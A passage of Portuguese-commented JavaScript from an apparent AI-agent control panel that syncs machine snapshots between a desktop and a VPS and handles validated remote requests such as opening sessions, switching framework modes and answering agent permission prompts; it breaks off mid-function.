 * Memória do processo, não disco: é estado do processo vivo, e a pergunta que
 * ele responde ("está funcionando AGORA") não sobrevive a um reinício mesmo. */
let ultimoEmpurrao = null
/* CC-735: relógios do ciclo curto (pedido de permissão aberto) e de "ele está
   olhando o painel da outra máquina". */
let ultimoEnvioEm = 0
let vendoDeLaAte = 0

/* Plano do cockpit 2, M5 e M7: o retrato DESTA máquina, pronto para viajar na
 * resposta do empurrão, mais a última fala das sessões paradas.
 *
 * ## Por que existe, e por que não é o `empurrar()`
 *
 * A topologia é torta e continua sendo: o desktop alcança a VPS, a VPS nunca
 * alcança o desktop atrás de NAT. Então a única direção VPS para desktop que
 * existe é a RESPOSTA do empurrão, que já carrega os pedidos desde o CC-166.
 * É por ela que o retrato volta, e é isso que faz "ambos" existir no desktop.
 * Sem porta nova, sem rota nova, sem chave nova: mesmo token, mesmo HTTPS,
 * mesma validação campo a campo na chegada.
 *
 * `empurrar()` MONTA E ENVIA, e não dá para reusar só a primeira metade sem
 * reescrever a função de outra rota. Esta monta e devolve, com o que é barato:
 * jobs, portas, uso do plano, travas, framework e serviço. Fora ficam as horas
 * (varredura de 800 MB) e os backlogs, que continuam indo pelo empurrão normal
 * de quem tem o que empurrar.
 *
 * O cache de 20s é requisito, não enfeite: isto responde a um pedido que chega
 * de 30 em 30 segundos por máquina, e `readServers()` custa ~1,7s frio.
 */
/* CC-1110: as portas desta máquina como vão no pacote, agora COM a memória de cada uma. Antes o campo não existia,
   e toda linha de serviço de outra máquina dizia "sem leitura de memória" (a VPS mede, o pacote perdia o dado). */
async function servidoresParaOPacote() {
  const S = await import('./servers.mjs')
  const lista = S.readServers({ semEspera: true }) || []
  const mem = await memoriaDosProcessos([...new Set(lista.map((x) => x.pid).filter(Boolean))]).catch(() => new Map())
  return lista.map((x) => ({
    pid: x.pid, name: x.name, ports: x.ports, kind: x.kind,
    project: x.project, path: x.path, sub: x.sub, since: x.since,
    memoria: mem.get(x.pid) || null,
  }))
}

/* CC-1122: o maior número de item de cada projeto desta máquina, lido do backlog.jsonl em disco (com o que ainda não
   foi commitado), para a outra máquina não escolher o mesmo. Vai no empurrão e no retrato. `null` se a leitura falhar. */
async function maioresIdsDaqui() {
  try {
    const B = await import('./backlog.mjs')
    return findProjects().map((raiz) => ({ projeto: path.basename(raiz), maiorId: B.maioresDoArquivo(B.caminhoPadrao(raiz)) }))
      .filter((x) => x.maiorId && Object.keys(x.maiorId).length)
  } catch { return null }
}

let retratoCache = { em: 0, pacote: null }
async function retratoDestaMaquina() {
  if (retratoCache.pacote && Date.now() - retratoCache.em < 20_000) return retratoCache.pacote
  const s = snapshot()
  const meus = s.jobs.filter((j) => !j.origem || j.origem.id === s.maquina.id)

  let servidores = null
  try {
    servidores = await servidoresParaOPacote()
  } catch { /* varredura falhou: o resto do retrato continua valendo */ }

  let retrato = { travas: null, framework: null }
  try {
    const T = await import('./travasDaMaquina.mjs')
    retrato = { travas: T.travasDaqui(), framework: T.frameworkDaqui(meus) }
  } catch { /* versão sem o módulo: o campo não viaja */ }

  let servico = null
  try { servico = { ...(await estadoServicoAsync()), raiz: path.resolve(RAIZ_DO_PAINEL) } } catch { /* SO sem este caminho */ }

  /* CC-1060: o retrato também marca quem mora num terminal do painel. Medido em 18/10: o leve e o completo marcavam e
     este não; quando ele chegava por último na VPS, a sessão de teste do PC perdia a marca (terminal: undefined) e,
     com ela, o campo de mensagem do cartão e o caminho da mensagem. */
  const pacote = montarPacote({
    maquina: s.maquina, jobs: await marcarNoTerminal(await comUltimaFala(meus)), uso: s.uso, servidores,
    travas: retrato.travas, framework: retrato.framework, servico,
    codigo: await import('./codigoDaMaquina.mjs').then((M) => M.codigoDaqui()).catch(() => null),
    /* CC-1111: causa medida de "a semana do PC diz só ele": este retrato é o ÚNICO caminho da VPS para o PC e
       nunca levou horas (varredura cara), então o PC não tinha como somar. Vai só a semana, que sai do cache de
       tempo já em disco (barato); sem `projetos`, de propósito, para a tela Tempo não achar que veio o completo. */
    tempo: await import('./cockpit2.mjs').then((M) => { const sem = M.semanaParaPacote(); return sem ? { semana: sem } : null }).catch(() => null),
    maioresIds: await maioresIdsDaqui(),
  })
  retratoCache = { em: Date.now(), pacote }
  return pacote
}

/* A última fala do agente entra SÓ nas sessões paradas esperando ele: é onde
   a frase decide alguma coisa, e ler a cauda de toda sessão viva a cada 30s
   seria pagar caro por texto que ninguém leria. Falha vira campo ausente, que
   do outro lado é "não sei dizer" e faz o cartão oferecer abrir. */
async function comUltimaFala(jobs) {
  try {
    const C2 = await import('./cockpit2.mjs')
    // CC-1131: a do Codex vai sempre, porque a fala dele já está na memória e é por ela que a VPS acha a conversa
    return jobs.map((j) => (j.status === 'waiting' || j.ferramenta === 'codex' ? { ...j, ultimaFala: C2.falaDeJob(j) } : j))
  } catch { return jobs }
}

/* CC-1060: quais sessões daqui moram num terminal do painel, e portanto
   aceitam texto digitado no Cockpit da outra máquina. */
let haSessaoNoTerminal = false
async function marcarNoTerminal(jobs) {
  const noTerminal = Object.values(await estadoRemoto().catch(() => ({}))).filter((x) => x?.sessao && x.conversa).map((x) => x.conversa)
  /* CC-1120: sessão fora do terminal do painel com o ouvido vivo também recebe, pela caixa. Entra no ciclo curto
     para a mensagem digitada lá chegar em segundos. */
  const comOuvido = ouvidosVivos()
  /* Medido em 23/11: com o ouvido em toda sessão, o ciclo curto ficava ligado sempre, os envios se acumulavam e o
     painel passou de 75 s por resposta. O ouvido recebe pelo envio completo (até 30 s); o ciclo curto é só do terminal. */
  haSessaoNoTerminal = noTerminal.length > 0
  let C2 = null
  try { C2 = await import('./cockpit2.mjs') } catch { /* sem o módulo: o pacote vai sem a conversa */ }
  const desta = (j) => (c) => c === j.sessionId || (String(j.id || '').length >= 8 && c.startsWith(j.id))
  return jobs.map((j) => {
    const conv = noTerminal.find(desta(j))
    const ouv = comOuvido.find(desta(j))
    /* CC-1060: a sessão que mora no terminal leva o rabo da conversa, para a outra máquina mostrar o chat. */
    let conversaApp = null
    /* CC-1120: só a de terminal. Com o ouvido em toda sessão, ler a conversa de cada uma a cada 3 s deixou o painel
       levando mais de 75 s por resposta (medido em 23/11). A sessão com ouvido recebe texto do mesmo jeito. */
    if (conv && C2) { try { conversaApp = C2.conversaParaPacote(conv) } catch { conversaApp = null } }
    return { ...j, terminal: Boolean(conv), ouvido: Boolean(ouv), conversaApp }
  })
}

/**
 * CC-1060, M5: o envio leve. Pedido dele em 12/10: *"eu queria que fosse um
 * sincronismo imediato"*. O completo pesa ~450 KB e vai de 30 em 30 segundos;
 * este leva só as sessões e as permissões, sem pedir o retrato de volta, e
 * roda de 2 em 2 segundos enquanto ele olha o painel da outra máquina. Os
 * pedidos voltam na mesma carona, então a mensagem que ele digitou lá desce
 * no envio seguinte.
 */
export async function empurrarLeve() {
  const { token, enviarPara, ativo } = readConfig().federacao || {}
  if (!token || !enviarPara || ativo === false) return { ok: false, erro: 'federação não configurada' }
  const s = snapshot()
  const meus = s.jobs.filter((j) => j.origem?.id === s.maquina.id)
  const pacote = {
    ...montarPacote({
      maquina: s.maquina, jobs: await marcarNoTerminal(await comUltimaFala(meus)), servidores: null,
      permissoes: (() => { try { return lerPedidosDoGancho().filter((p) => !p.coderoom) } catch { return [] } })(),
    }),
    leve: true,
  }
  ultimoEnvioEm = Date.now()
  const r = await enviarPacote({ enviarPara, token, pacote, semRetrato: true })
  if (r?.ok && r.vendo) vendoDeLaAte = Date.now() + 40_000
  if (r?.ok && r.pedidos?.length) await atenderPedidos(r.pedidos)
  return r
}

/* CC-263: exportada para o modo `cc reportar`, que empurra sem levantar tela.
   É o coração do serviço do Windows: a mesma função que o painel já usava no
   timer de 30s, agora alcançável de fora. */
export async function empurrar({ comTempo = null, comPastas = null } = {}) {
  const cfg = readConfig()
  const { token, enviarPara, ativo } = cfg.federacao || {}
  if (!token || !enviarPara) return { ok: false, erro: 'federação não configurada' }
  if (ativo === false) return { ok: false, erro: 'sincronização pausada' }

  const s = snapshot()
  const meus = s.jobs.filter((j) => j.origem?.id === s.maquina.id)

  const agora = Date.now()
  const mandarTempo = comTempo ?? (agora - ultimoTempoEnviado > INTERVALO_TEMPO_MS && agora >= tempoAdiadoAte)
  let tempo = null
  if (mandarTempo) {
    try {
      // Só os totais por projeto: `dias` e `sessoes` são o que engorda o
      // resumo, e a outra ponta não usa nenhum dos dois para somar.
      const r = resumoTempo({ corteMin: 15 })
      tempo = {
        corteMin: r.corteMin,
        projetos: (r.projetos || []).map((p) => ({
          projeto: p.projeto, ativoMs: p.ativoMs, tokens: p.tokens,
        })),
      }
      /* CC-1111: campo novo e OPCIONAL, os últimos 7 dias por dia + trechos, para a Início da outra
         máquina somar a semana das duas. Pacote sem ele (versão velha) segue valendo. */
      try { const sem = (await import('./cockpit2.mjs')).semanaParaPacote(); if (sem) tempo.semana = sem } catch { /* sem a semana */ }
    } catch { /* varredura falhou: manda o resto, tempo vai na próxima */ }
  }

  /* CC-165: o backlog de cada projeto vai junto, a cada ciclo.
     Medido antes de entrar: ler o roadmap dos 23 projetos custa 14ms, três
     ordens de grandeza abaixo da varredura de tempo, então não precisa do
     relógio próprio que as horas precisaram. Só o RESUMO viaja: o arquivo em
     si é do git, e duas cópias do mesmo ROADMAP.md em canais diferentes seria
     duas verdades. */
  let backlogs = null
  try {
    backlogs = resumirBacklogs(findProjects().map((raiz) => ({
      projeto: path.basename(raiz),
      mapa: lerRoadmap(raiz),
    })))
  } catch { /* varredura falhou: o resto do pacote continua valendo */ }

  /* CC-263: o pacote leva também a lista DELE desta máquina e o que as outras
     ferramentas estão fazendo aqui. Cada leitura é protegida: uma falha em
     qualquer delas não pode impedir o envio do resto, senão a máquina inteira
     some do painel por causa de um campo. */
  let meuDaqui = null
  try {
    const M = await import('./meu.mjs')
    meuDaqui = M.ler().tarefas.filter((t) => !t.feito)
  } catch { meuDaqui = null }

  /* Quais das três ferramentas existem NESTA máquina. Lido do catálogo do gate,
     que já é a fonte de quem é quem; aqui só se acrescenta se o binário está
     instalado, que é o que muda de máquina para máquina.
     `null` continua sendo "não sei dizer", e é o que sai quando o catálogo não
     pode ser lido. */
  let agentesDaqui = null
  try {
    const { AGENTES_GATE } = await import('./gateAgentes.mjs')
    /* `resolverBinario` mora em `paineis.mjs`, e não em `platform.mjs`: ele
       nasceu para o botão do escritório, quando um binário instalado por npm
       global não estava no PATH do serviço systemd e o botão respondia "ok" sem
       subir nada. O mesmo problema vale aqui. */
    const { resolverBinario } = await import('./paineis.mjs')
    agentesDaqui = Object.entries(AGENTES_GATE).map(([id, a]) => ({
      id,
      rotulo: a.rotulo,
      paga: a.paga,
      instalado: typeof resolverBinario === 'function' ? Boolean(resolverBinario(a.binario)) : null,
    }))
  } catch { agentesDaqui = null }

  /* CC-340: o retrato das travas e do framework desta máquina.
     Barato de propósito (um `settings.json` e um `estado.json` por projeto já
     citado nos jobs), então cabe no empurrão de 30s sem a ressalva que existe
     para as horas. Falha vira `null`, nunca lista vazia: "não sei dizer" e
     "não tem nenhuma" levam a conclusões opostas do outro lado. */
  let retrato = { travas: null, framework: null }
  try {
    const T = await import('./travasDaMaquina.mjs')
    retrato = { travas: T.travasDaqui(), framework: T.frameworkDaqui(meus) }
  } catch { /* módulo ausente numa versão antiga: o campo simplesmente não viaja */ }

  /* CC-452: o serviço de fundo desta máquina está instalado? está rodando?
     `estadoServico()` sabia responder desde sempre e nunca entrava no pacote,
     então daqui era impossível distinguir "o serviço está de pé e empurrando"
     de "o serviço morreu e quem empurra é o painel aberto à mão" — as duas
     coisas produzem exatamente o mesmo sinal. É o mesmo buraco que as travas
     tiveram até 25/08, e que deixou uma pendência dez dias sem poder ser
     confirmada nem fechada.
     Barato como o retrato acima (um `schtasks`/`systemctl`), então cabe no
     empurrão de 30s. A versão ASSÍNCRONA de propósito: a síncrona usa
     `execFileSync` e travaria o event loop junto com o stream dos agentes.
     Falha vira `null`, nunca `false`: "não sei dizer" e "não está instalado"
     levam a conclusões opostas do outro lado. */
  let servico = null
  try {
    /* CC-453: junto vai ONDE o cockpit mora nesta máquina, e é a peça que
       fazia o cartão de instalar o serviço nunca aparecer.
       A VPS descobria isso procurando o texto `proj_controlcenter` no caminho
       de um agente qualquer — nome que ele aposentou em 23/08 ao tirar o
       prefixo de tipo das pastas. A busca devolvia `null` sempre, e o cartão
       sumia sem erro nenhum. Trocar o texto por `cockpit` seria pior: quebra
       de novo no próximo renome, e casa com qualquer pasta que tenha a palavra
       (o PC já tem duas).
       `RAIZ_DO_PAINEL` sai do caminho DESTE arquivo, então é a única resposta
       que não depende de nome de pasta, de haver agente rodando lá dentro, nem
       de adivinhação. Quem sabe onde o cockpit está é o cockpit. */
    servico = { ...(await estadoServicoAsync()), raiz: path.resolve(RAIZ_DO_PAINEL) }
  } catch { /* versão antiga ou SO sem este caminho */ }

  /* CC-353: a varredura de portas, no ritmo dela. `null` quando não é a vez,
     e o campo herda o anterior em vez de zerar: é o mesmo desenho do tempo. */
  let servidores = null
  if (agora - ultimoServidoresEnviado > INTERVALO_SERVIDORES_MS) {
    try {
      /* Só o que a outra ponta usa para desenhar a linha. O objeto cru traz
         linha de comando inteira, que é o que engorda o pacote. */
      servidores = await servidoresParaOPacote()
    } catch { /* varredura falhou: manda o resto, os servidores vão na próxima */ }
  }

  const pacote = montarPacote({
    /* `comUltimaFala`: plano do cockpit 2, M7. Só as sessões paradas levam a
       frase, e é o que faz o cartão da outra máquina dizer o que o agente
       perguntou em vez de repetir o assunto. */
    maquina: s.maquina, jobs: await marcarNoTerminal(await comUltimaFala(meus)), uso: s.uso, tempo, backlogs, servidores,
    meu: meuDaqui, agentes: agentesDaqui, limites: null,
    travas: retrato.travas, framework: retrato.framework, servico,
    codigo: await import('./codigoDaMaquina.mjs').then((M) => M.codigoDaqui()).catch(() => null),
    hw: await estadoMaquina().then((m) => (m ? { cpu: m.cpu, ram: m.ram, gpu: m.gpu } : null)).catch(() => null),
    // CC-735: os pedidos de permissão abertos aqui, para serem respondidos de lá
    permissoes: (() => { try { return lerPedidosDoGancho().filter((p) => !p.coderoom) } catch { return [] } })(),
    /* CC-861: as pastas desta máquina vão no primeiro empurrão que chega e quando o comando
       `cc registro enviar` pede. Medir `ativo` roda git em cada pasta: a cada 30s seria caro. */
    pastas: (comPastas ?? !pastasEnviadas) ? await import('./migrarRegistro.mjs').then((M) => M.pastasParaEnviar(findProjects())).catch(() => null) : null,
    maioresIds: await maioresIdsDaqui(),
  })
  ultimoEnvioEm = Date.now()
  /* O envio completo pesa ~760 KB (medido em 22/12, sem as horas) e a VPS leva de 1 a 17 s para recebê-lo:
     todo completo tem 60 s. Só o leve (55 KB, ~1 s) fica com 10 s. */
  const r = await enviarPacote({ enviarPara, token, pacote, limiteMs: LIMITE_ENVIO_COM_TEMPO_MS })
  if (tempo && !r?.ok && /timeout|aborted/i.test(String(r?.erro || ''))) tempoAdiadoAte = agora + ADIA_TEMPO_APOS_ESTOURO_MS
  if (r?.ok && pacote.pastas) pastasEnviadas = true
  /* CC-735: a outra ponta diz se ele está olhando o painel de lá agora. Com
     isso o gancho daqui espera a resposta dele em vez de sair calado. */
  if (r?.ok && r.vendo) vendoDeLaAte = Date.now() + 40_000

  /* Plano do cockpit 2, M6: a carona de VOLTA.
   *
   * O outro lado devolve o retrato dele (e o das outras máquinas que ele
   * conhece) quando o `enviar()` pede pelo cabeçalho. Guardar aqui é o que faz
   * ESTA máquina enxergar a outra: `lerPacotes()` já é lido por `/api/jobs`,
   * `/api/servers`, `/api/projetos/painel` e `/api/tempo`, então as telas
   * passam a mostrar as duas sem nenhuma delas mudar.
   *
   * Cada retrato é validado campo a campo pelo mesmo `validarPacote` da porta
   * de entrada: o que chega pela rede nunca é gravado como veio. O retrato
   * desta própria máquina é descartado, senão o painel leria a si mesmo como
   * se fosse gente de fora. Dentro de `try` porque roda no ciclo de 30s. */
  if (r?.ok && Array.isArray(r.retratos)) {
    for (const bruto of r.retratos.slice(0, 10)) {
      try {
        const v = validarPacote(bruto)
        if (!v.ok || v.pacote.maquina.id === s.maquina.id) continue
        gravarPacote(v.pacote)
      } catch { /* um retrato ruim não pode derrubar o ciclo do resto */ }
    }
  }
  /* CC-208: o relógio das horas só anda quando o envio CHEGA.
   *
   * Antes ele era carimbado assim que a varredura terminava, ainda dentro do
   * `try`. Envio que falhava (rede caída, VPS reiniciando, token errado)
   * jogava fora uma varredura de centenas de MB e, pior, marcava a hora como
   * enviada: os próximos dez minutos de empurrões iam sem `tempo`, e a outra
   * ponta ficava esse tempo todo sem saber as horas. É o mesmo defeito que o
   * CC-205 conserta do outro lado, e aqui na origem.
   *
   * Custo de tentar de novo: uma varredura a cada 30s enquanto a rede estiver
   * caída. Aceitável, e some sozinho no primeiro envio que passar. */
  if (tempo && r?.ok) ultimoTempoEnviado = agora
  /* Só marca quando CHEGOU, mesma regra do tempo: envio que falha não pode
     jogar fora a varredura e ainda calar os próximos dois minutos. */
  if (servidores && r?.ok) ultimoServidoresEnviado = agora
  ultimoEmpurrao = {
    em: Date.now(),
    ok: Boolean(r?.ok),
    erro: r?.ok ? null : (r?.erro || `resposta ${r?.status || 'sem status'}`),
    jobs: meus.length,
    comTempo: Boolean(tempo),
    para: enviarPara,
  }

  /* CC-446: o envio vira linha de HISTÓRICO, em disco.
   *
   * Pedido dele na primeira mensagem de 30/08: *"preciso que esse standalone me
   * diga como tá a conexão e os arquivos que tão passando pela conexão, tipo um
   * log mesmo"*. Até aqui existia só a variável acima, com UM registro, que
   * some quando o processo reinicia — e ele reinicia no logon, ao publicar e a
   * cada clique em reiniciar. Um log que morre nesses momentos não responde
   * "funcionou enquanto eu estava fora?".
   *
   * Vai com o QUE foi dentro, que é a outra metade da pergunta dele: quantos
   * projetos, quantas frentes de roadmap, e o tamanho. Dentro de `try` porque
   * isto roda no ciclo de 30 segundos: falhar em gravar o log não pode derrubar
   * o envio seguinte. */
  try {
    const D = await import('./diarioEnvios.mjs')
    D.registrar({
      ...ultimoEmpurrao,
      projetos: (backlogs || []).length,
      frentes: (backlogs || []).reduce((a, b) => a + (b.lista?.length || 0), 0),
      bytes: Buffer.byteLength(JSON.stringify(pacote)),
    })
  } catch { /* o log é testemunha, nunca obstáculo */ }

  if (r?.ok && r.pedidos?.length) await atenderPedidos(r.pedidos)
  /* CC-440, Plano de Unificação: as regras que a outra máquina DECLARA.
     Diferente dos pedidos acima, que são evento e acontecem uma vez, isto é
     estado: vale sempre, e quem divergir volta na sincronia seguinte. */
  if (r?.ok && r.regras) await obedecerRegras(r.regras, r.maquina || null)
  /* CC-540: a lista do registro central volta na mesma carona; guarda como
     espelho de leitura. Sempre que `ok`, mesmo lista vazia — lista vazia de
     verdade é diferente de "não perguntei". */
  if (r?.ok && Array.isArray(r.registro)) await espelharRegistro(r.registro)
  return r
}

/**
 * As regras que ESTA máquina declarou para outra, prontas para viajar.
 *
 * Síncrona e barata (um JSON pequeno), porque roda dentro do POST que recebe o
 * pacote, a cada 30 segundos, por máquina. Falha de leitura devolve `{}`, que
 * é "não declaro nada", e nunca `null`: do outro lado, campo ausente e objeto
 * vazio precisam significar a mesma coisa segura, que é não mudar nada.
 */
function regrasDeclaradasPara(nomeDaMaquina) {
  if (!nomeDaMaquina) return {}
  try {
    const arq = path.join(casaClaude(), 'cockpit-regras.json')
    const tudo = JSON.parse(fs.readFileSync(arq, 'utf8'))
    return tudo[nomeDaMaquina] || {}
  } catch { return {} }
}

/**
 * CC-540: a lista inteira do registro central, pronta pra viajar na carona.
 *
 * Devolve `[]` em vez de lançar quando o módulo falha em ler — mesma regra
 * de `regrasDeclaradasPara`: erro daqui nunca pode derrubar o ciclo de 30s.
 */
async function registroParaResposta() {
  try {
    const Reg = await import('./projetoRegistro.mjs')
    return Reg.listar()
  } catch { return [] }
}

/**
 * CC-540: quem EMPURROU o pacote guarda o que voltou como espelho de
 * leitura. Nunca é a fonte de verdade — só o que se sabia da última vez que
 * a rede funcionou, pra a tela não ficar cega quando a VPS estiver fora.
 */
async function espelharRegistro(projetos) {
  try {
    const Reg = await import('./projetoRegistro.mjs')
    Reg.espelhar(projetos)
  } catch { /* espelho é conveniência, nunca obstáculo */ }
}

/**
 * CC-440: obedecer ao que a outra máquina declarou.
 *
 * Aprovado por ele em 11/09 na forma completa: *"a VPS decide a regra (qual
 * trava vale, qual modo, qual perfil) e o PC executa o que ela mandou na
 * última sincronia"*.
 *
 * As quatro travas moram em `regras.mjs` e são testadas lá; aqui só se aplica
 * o que `diferencas()` apontou, pelo MESMO caminho que já atende os pedidos.
 * Duas formas de aplicar a mesma coisa é como o modo passou a divergir da tela
 * em 27/08, e não vai acontecer de novo por este arquivo.
 *
 * Nunca lança: roda dentro do ciclo de 30s, e uma exceção aqui mataria o
 * empurrão seguinte junto.
 */
async function obedecerRegras(declaracoes, deMaquina) {
  try {
    const R = await import('./regras.mjs')
    const FD = await import('./frameworkDisco.mjs')

    /* O estado ATUAL de cada projeto desta máquina, que é contra o que a
       declaração é comparada. `mexidoEm` é o que faz a trava da escolha local
       valer: sem ele, o clique dele no painel seria desfeito no minuto
       seguinte. */
    const local = {}
    for (const projeto of Object.keys(declaracoes || {})) {
      const dir = cwdDoProjeto(projeto)
      if (!dir) continue
      const raiz = FD.acharRaiz(dir)
      if (!raiz) continue
      const e = FD.ler(raiz, { sessao: null })
      if (!e) continue
      local[projeto] = { ligado: e.ligado, modo: e.modo, metodo: e.metodo, modulos: e.modulos, mexidoEm: e.mexidoEm || e.em || null }
    }

    const mudancas = R.diferencas(declaracoes, local)
    const aplicaveis = mudancas.filter((m) => m.campo && !m.pulou)
    if (!aplicaveis.length) return

    for (const m of aplicaveis) {
      const dir = cwdDoProjeto(m.projeto)
      if (!dir) continue
      if (m.campo === 'modo') await atenderPedidos([{ acao: 'framework-modo', projeto: m.projeto, modo: m.para }])
      else if (m.campo === 'ligado') await atenderPedidos([{ acao: m.para ? 'framework-ligar' : 'framework-desligar', projeto: m.projeto }])
      else if (m.campo === 'modulo') await atenderPedidos([{ acao: 'framework-modulo', projeto: m.projeto, modulo: m.modulo, ligado: m.para }])
    }
    R.registrar(aplicaveis, { de: deMaquina })
    console.error(`[federação] ${aplicaveis.length} regra(s) aplicadas por declaração de ${deMaquina || 'outra máquina'}`)
  } catch (e) {
    console.error('[federação] não consegui obedecer às regras declaradas:', e?.message || e)
  }
}

/**
 * CC-166: os pedidos que voltaram na carona da resposta.
 *
 * A trava é uma só, e é a que ele escolheu entre três desenhos: **o pedido
 * carrega um NOME de projeto, e `cwdDoProjeto` só resolve o que esta máquina
 * já conhece**. Nome que não bate com projeto nenhum não vira caminho, não
 * vira comando, não faz nada. Com comando livre no lugar disso, quem
 * escrevesse na fila do servidor rodaria qualquer coisa no PC dele.
 *
 * Nunca lança: isto roda dentro do timer de 30s, e uma exceção aqui mataria o
 * empurrão seguinte junto.
 */
/* CC-1060: o que aconteceu com cada mensagem vinda da outra máquina, em arquivo.
   O painel escreve em `console.error` e isso se perde (sem janela, sem log): foi assim que
   um pedido sumiu em 18/10 sem deixar rastro. Guarda as últimas 100 linhas. */
function registrarMensagemRemota(linha) {
  try {
    const arq = path.join(casaClaude(), 'control-center-mensagens.jsonl')
    let antes = []
    try { antes = fs.readFileSync(arq, 'utf8').split('\n').filter(Boolean) } catch { /* primeira vez */ }
    antes.push(JSON.stringify({ em: new Date().toISOString(), ...linha }))
    fs.writeFileSync(arq, antes.slice(-100).join('\n') + '\n')
  } catch { /* registrar é conforto, entregar é o pedido */ }
}

async function atenderPedidos(pedidos) {
  for (const p of pedidos.slice(0, 3)) { // teto por ciclo: fila estranha não vira enxame de sessões
    try {
      /* CC-735: resposta a um pedido de permissão daqui, dada na outra
         máquina. Não tem projeto: vai direto ao gancho, que só conhece os
         pedidos que ele mesmo abriu. Id e decisão conferidos de novo aqui. */
      if (p.acao === 'permissao') {
        const r = ID_GANCHO.test(String(p.idGancho || '')) && DECISOES_REMOTAS.includes(p.decisao)
          ? await responderGancho(p.idGancho, p.decisao)
          : { ok: false, erro: 'pedido ou decisão inválidos' }
        console.error(`[federação] permissão ${p.idGancho}: ${p.decisao}, a pedido de ${p.de || 'outra máquina'}: ${r.ok ? 'ok' : 'recusado, ' + r.erro}`)
        continue
      }
      /* CC-1060: mensagem (ou tecla) digitada no Cockpit da outra máquina para
         uma sessão daqui. A conversa pode vir pelo id curto do pacote: resolve
         pelo terminal do painel, o único lugar onde digitar é permitido. */
      if (p.acao === 'mensagem') {
        // CC-1114: a regra (só terminal do painel daqui, texto limpo de novo) mora em federacao.mjs, onde o teste a alcança
        const r = await entregarMensagemRemota(p, { sessoes: estadoRemoto, enviar: mensagemDecisao, apertarTecla: teclaSessao })
        console.error(`[federação] mensagem para ${String(p.conversa).slice(0, 8)}, a pedido de ${p.de || 'outra máquina'}: ${r.ok ? 'entregue' : 'recusada, ' + r.erro}`)
        registrarMensagemRemota({ conversa: String(p.conversa), de: p.de || null, tecla: p.tecla || null, ok: Boolean(r.ok), erro: r.ok ? null : (r.erro || 'falhou'), pedidoEm: p.em || null })
        continue
      }
      const dir = cwdDoProjeto(null, p.projeto)
      if (!dir) {
        console.error(`[federação] pedido recusado, projeto desconhecido: ${p.projeto}`)
        continue
      }

      /* CC-341: o recado agora tem tipo. Pedido antigo não tem o campo, e conta
         como sessão: pacote em trânsito na hora da atualização não pode virar
         ação nenhuma por engano. */
      const acao = p.acao || 'sessao'
      if (acao === 'sessao') {
        await ligarRemoto(p.projeto, dir, { mais: false })
        console.error(`[federação] sessão aberta a pedido de ${p.de || 'outra máquina'}: ${p.projeto}`)
        continue
      }

      if (acao === 'framework-ligar' || acao === 'framework-desligar') {
        const r = acao === 'framework-ligar' ? ligarFramework(dir) : desligarFramework(dir)
        console.error(`[federação] framework ${acao === 'framework-ligar' ? 'ligado' : 'desligado'} `
          + `a pedido de ${p.de || 'outra máquina'}: ${p.projeto}${r?.ok ? '' : ` (recusado: ${r?.erro})`}`)
        continue
      }

      if (acao === 'framework-modo') {
        /* O modo é resolvido AQUI, pelo motor, e não na ponta que pediu.
           `acharModo` aceita apelido e título ("continuativo", "autônomo") e
           devolve nulo para o que não existe. Gravar o texto cru foi o que já
           DESLIGOU as travas em silêncio uma vez, com o quadro anunciando um
           modo que não estava valendo. */
        const achado = acharModoFramework(p.modo)
        if (!achado) {
          console.error(`[federação] modo desconhecido, pedido recusado: ${p.modo} (${p.projeto})`)
          continue
        }
        /* CC-344: escolher um modo LIGA o framework, como no controle local.
         *
         * Sem isto o pedido trocava o campo `modo` e deixava `ligado: false`,
         * então o projeto ficava com um modo escolhido e nada valendo, e nenhuma
         * trava aparecia. Foi o que ele viu: *"mesmo ligando os modos não
         * aparece mais aquelas travas"*. Medido no estado que o PC reportava:
         * `proj_controlcenter` em `restritivo` com `ligado: false`.
         *
         * O encadeamento fica AQUI, e não em quem pede: quem pede está do outro
         * lado da rede e não sabe se o projeto existe, quanto mais se está
         * ligado. É a mesma razão de o nome do projeto ser resolvido aqui. */
        const antes = lerFramework(dir)
        if (!antes || antes.ligado === false) {
          const l = ligarFramework(dir)
          if (!l?.ok && !l?.estado) {
            console.error(`[federação] não deu para ligar ${p.projeto}: ${l?.erro}`)
            continue
          }
        }
        const estado = lerFramework(dir)
        if (!estado) {
          console.error(`[federação] ${p.projeto} não tem framework para trocar de modo`)
          continue
        }
        /* `trocarModo` e não gravação direta: ele limpa as autorizações da fase
           e escreve a linha no histórico. Trocar o campo na mão deixaria
           autorização dada num modo valendo dentro de outro. */
        const troca = trocarModoFramework(estado, achado.id, { quando: new Date().toISOString() })
        if (!troca.ok) {
          console.error(`[federação] troca recusada (${p.projeto}): ${troca.erro}`)
          continue
        }
        gravarFramework(dir, troca.estado)
        console.error(`[federação] framework de ${p.projeto} passou para ${achado.id}, `
          + `a pedido de ${p.de || 'outra máquina'}`)
        continue
      }

      if (acao === 'framework-modulo') {
        /* O catálogo é conferido AQUI, do mesmo jeito que o nome do projeto:
           quem pede está do outro lado da rede. `MODULOS_HOOKS` é o mesmo mapa
           que a rota local usa, então as duas pontas recusam a mesma coisa. */
        if (!MODULOS_HOOKS[p.modulo]) {
          console.error(`[federação] trava desconhecida, pedido recusado: ${p.modulo} (${p.projeto})`)
          continue
        }
        setModuloProjeto(p.projeto, p.modulo, !!p.ligar)
        console.error(`[federação] trava ${p.modulo} de ${p.projeto} `
          + `${p.ligar ? 'ligada' : 'desligada'}, a pedido de ${p.de || 'outra máquina'}`)
        continue
      }

      /**
       * CC-433 caminho 2, escolhido por ele em 30/08 ("quero"): definir o MVP
       * de um projeto desta máquina a partir da outra.
       *
       * Pergunta que originou: *"por que nas versões dos projetos do PC eu não
       * tenho as mesmas configurações que eu tenho nos que estão na VPS,
       * exemplo definição de MVP?"*. Ver de lá já funcionava (CC-445); isto é
       * escrever de lá.
       *
       * ⚠️ **RECUSA criar framework onde não existe, e é a diferença entre este
       * ramo e o do modo.** Escolher modo LIGA o framework de propósito (CC-344,
       * porque escolher modo com o framework desligado deixava tudo sem valer).
       * Definir MVP não liga: ligar o gate é decisão de quem senta na máquina, e
       * fazer isso de longe transformaria um pedido de conteúdo num pedido de
       * trava. O erro fica no log e o pedido morre aqui.
       *
       * O que chega é DADO: nome e critérios, já cortados de quem pediu e
       * cortados de novo aqui, porque quem executa não pode depender de quem
       * pede ter limitado. Nenhum caminho, nenhum comando.
       */
      if (acao === 'framework-mvp') {
        const estadoMvp = lerFramework(dir)
        if (!estadoMvp) {
          console.error(`[federação] ${p.projeto} não tem framework: MVP recusado`)
          continue
        }
        const pedido = p.mvp && typeof p.mvp === 'object' && !Array.isArray(p.mvp) ? p.mvp : null
        if (!pedido) {
